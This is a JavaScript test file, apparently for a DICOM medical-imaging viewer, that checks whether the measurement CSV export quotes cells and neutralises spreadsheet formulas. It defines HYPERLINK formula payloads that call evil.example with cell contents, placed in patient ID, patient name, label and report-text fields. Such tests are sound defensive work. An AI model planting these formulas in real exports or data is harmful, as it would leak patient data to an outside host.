import dcmjs from 'dcmjs';
import downloadCSVReport from './downloadCSVReport';
import formatPN from './formatPN';
import { filterMeasurementsByStudyUID } from './measurementFilters';
import { DicomMetadataStore } from '../services/DicomMetadataStore/DicomMetadataStore';
import MeasurementService from '../services/MeasurementService/MeasurementService';

const { naturalizeDataset } = dcmjs.data.DicomMetaDictionary;

const PATIENT_ID = '=HYPERLINK("http://evil.example/id?x="&C2)';
const PATIENT_NAME = '+HYPERLINK("http://evil.example/name?x="&A2)';
const LABEL = '-HYPERLINK("http://evil.example/label?x="&A2)';
const REPORT_TEXT = '@HYPERLINK("http://evil.example/text?x="&B2)';

function dicomJson({
  studyUID,
  seriesUID,
  sopUID,
  patientId,
  patientName,
  seriesDescription = 'CT',
  studyDescription = 'Study',
}) {
  return {
    '00080016': { vr: 'UI', Value: ['1.2.840.10008.5.1.4.1.1.2'] },
    '00080018': { vr: 'UI', Value: [sopUID] },
    '00080020': { vr: 'DA', Value: ['20200101'] },
    '00080060': { vr: 'CS', Value: ['CT'] },
    '00081030': { vr: 'LO', Value: [studyDescription] },
    '0008103E': { vr: 'LO', Value: [seriesDescription] },
    '00100010': { vr: 'PN', Value: [{ Alphabetic: patientName }] },
    '00100020': { vr: 'LO', Value: [patientId] },
    '0020000D': { vr: 'UI', Value: [studyUID] },
    '0020000E': { vr: 'UI', Value: [seriesUID] },
  };
}

function loadArchiveInstance(fields) {
  const instance = naturalizeDataset(dicomJson(fields));
  DicomMetadataStore.addInstances([instance]);
  return instance;
}

function readCsv(text) {
  const rows = [];
  let row = [];
  let value = '';
  let quoted = false;
  let wasQuoted = false;
  let i = 0;

  const pushField = () => {
    row.push({ value, quoted: wasQuoted });
    value = '';
    quoted = false;
    wasQuoted = false;
  };
  const pushRow = () => {
    pushField();
    rows.push(row);
    row = [];
  };

  while (i < text.length) {
    const character = text[i];
    if (quoted) {
      if (character === '"') {
        if (text[i + 1] === '"') {
          value += '"';
          i += 2;
          continue;
        }
        quoted = false;
        i += 1;
        continue;
      }
      value += character;
      i += 1;
      continue;
    }
    if (character === '"' && value === '' && !wasQuoted) {
      wasQuoted = true;
      quoted = true;
      i += 1;
      continue;
    }
    if (character === ',') {
      pushField();
      i += 1;
      continue;
    }
    if (character === '\n' || character === '\r') {
      pushRow();
      if (character === '\r' && text[i + 1] === '\n') {
        i += 1;
      }
      i += 1;
      continue;
    }
    value += character;
    i += 1;
  }
  if (value !== '' || wasQuoted || row.length) {
    pushRow();
  }
  return rows;
}

function expectFormulaSafe(csvText, payloads) {
  const cells = readCsv(csvText).flat();
  for (const cell of cells) {
    if (cell.value !== '') {
      expect(cell.quoted).toBe(true);
    }
    expect(cell.value.trimStart()).not.toMatch(/^[=+\-@]/);
  }
  for (const payload of payloads) {
    expect(cells.some(cell => cell.value === `'${payload}`)).toBe(true);
  }
  return cells;
}

describe('measurement CSV formula injection', () => {
  const downloads = [];
  let originalClick;

  beforeEach(() => {
    downloads.length = 0;
    originalClick = HTMLAnchorElement.prototype.click;
    HTMLAnchorElement.prototype.click = function captureDownload() {
      downloads.push({
        href: this.getAttribute('href'),
        filename: this.getAttribute('download'),
      });
    };
  });

  afterEach(() => {
    HTMLAnchorElement.prototype.click = originalClick;
  });

  async function exportedCsv() {
    expect(downloads).toHaveLength(1);
    expect(downloads[0].filename).toBe('MeasurementReport.csv');
    const prefix = 'data:text/csv;charset=utf-8,';
    expect(downloads[0].href.startsWith(prefix)).toBe(true);
    return decodeURI(downloads[0].href.slice(prefix.length));
  }

  function exportMeasurements(instance, label, text) {
    const measurementService = new MeasurementService();
    const source = measurementService.createSource('cornerstone', instance.SOPInstanceUID);
    const toMeasurementSchema = () => ({
      SOPInstanceUID: instance.SOPInstanceUID,
      FrameOfReferenceUID: '1.2.3.4.5',
      referenceStudyUID: instance.StudyInstanceUID,
      referenceSeriesUID: instance.SeriesInstanceUID,
      frameNumber: 1,
      displaySetInstanceUID: 'display-set',
      label,
      toolName: 'Length',
      metadata: { toolName: 'Length' },
      referencedImageId: 'wadors:image',
      points: [
        [0, 0, 0],
        [1, 0, 0],
      ],
      getReport: () => ({
        columns: ['Text'],
        values: [text],
      }),
    });
    measurementService.addMapping(source, 'Length', {}, () => null, toMeasurementSchema);
    measurementService.addRawMeasurement(
      source,
      'Length',
      {
        uid: instance.SOPInstanceUID,
        annotation: { data: {} },
      },
      toMeasurementSchema
    );

    const filter = filterMeasurementsByStudyUID(instance.StudyInstanceUID);
    downloadCSVReport(measurementService.getMeasurements(filter));
  }

  it('writes archive patient fields, the measurement label, and report text as quoted text', async () => {
    const instance = loadArchiveInstance({
      studyUID: '2.25.100',
      seriesUID: '2.25.101',
      sopUID: '2.25.102',
      patientId: PATIENT_ID,
      patientName: PATIENT_NAME,
    });

    expect(DicomMetadataStore.getSeries('2.25.100', '2.25.101').instances[0].PatientID).toBe(
      PATIENT_ID
    );
    expect(formatPN(instance.PatientName)).toBe(PATIENT_NAME);

    exportMeasurements(instance, LABEL, REPORT_TEXT);

    const csvText = await exportedCsv();
    const cells = expectFormulaSafe(csvText, [PATIENT_ID, PATIENT_NAME, LABEL, REPORT_TEXT]);
    expect(cells.some(cell => cell.value === '2.25.100')).toBe(true);
  });

  it('keeps a patient name that contains a comma inside one quoted field', async () => {
    const instance = loadArchiveInstance({
      studyUID: '2.25.200',
      seriesUID: '2.25.201',
      sopUID: '2.25.202',
      patientId: '12345',
      patientName: 'DOE^JOHN',
    });

    expect(formatPN(instance.PatientName)).toBe('DOE, JOHN');
    exportMeasurements(instance, 'Length', '12 mm');

    const csvText = await exportedCsv();
    const cells = expectFormulaSafe(csvText, []);
    expect(cells.some(cell => cell.value === 'DOE, JOHN')).toBe(true);
    expect(cells.some(cell => cell.value === '12345')).toBe(true);
  });
});
